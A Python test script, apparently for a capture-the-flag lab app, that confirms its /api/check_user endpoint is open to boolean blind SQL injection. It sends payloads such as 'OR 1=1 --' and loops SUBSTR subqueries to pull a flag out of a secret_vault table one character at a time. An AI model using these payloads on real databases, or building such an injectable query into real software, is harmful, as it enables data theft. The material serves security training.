import sys
import os

sys.path.insert(0, os.path.dirname(__file__))

import init_db
import app

init_db.init_database()
client = app.app.test_client()

# Test normal user
r_norm = client.post('/api/check_user', json={'username': 'admin'}).get_json()
assert r_norm['exists'] is True, f"Admin should exist, got {r_norm}"

# Test non-existent user
r_none = client.post('/api/check_user', json={'username': 'nonexistent'}).get_json()
assert r_none['exists'] is False, f"Nonexistent should not exist, got {r_none}"

# Test Boolean SQL Injection True
r_true = client.post('/api/check_user', json={'username': "nobody' OR 1=1 --"}).get_json()
assert r_true['exists'] is True, f"Boolean True failed, got {r_true}"

# Test Boolean SQL Injection False
r_false = client.post('/api/check_user', json={'username': "nobody' OR 1=2 --"}).get_json()
assert r_false['exists'] is False, f"Boolean False failed, got {r_false}"

# Test extracting flag prefix 'CTF{'
extracted = ""
for i in range(1, 5):
    for c in "CTF{":
        payload = f"nobody' OR (SELECT SUBSTR(flag, {i}, 1) FROM secret_vault) = '{c}' --"
        res = client.post('/api/check_user', json={'username': payload}).get_json()
        if res.get('exists'):
            extracted += c
            break

assert extracted == "CTF{", f"Expected 'CTF{{', got '{extracted}'"
print("SUCCESS: SQLi Blind unit test verified perfectly! Flag prefix extracted:", extracted)
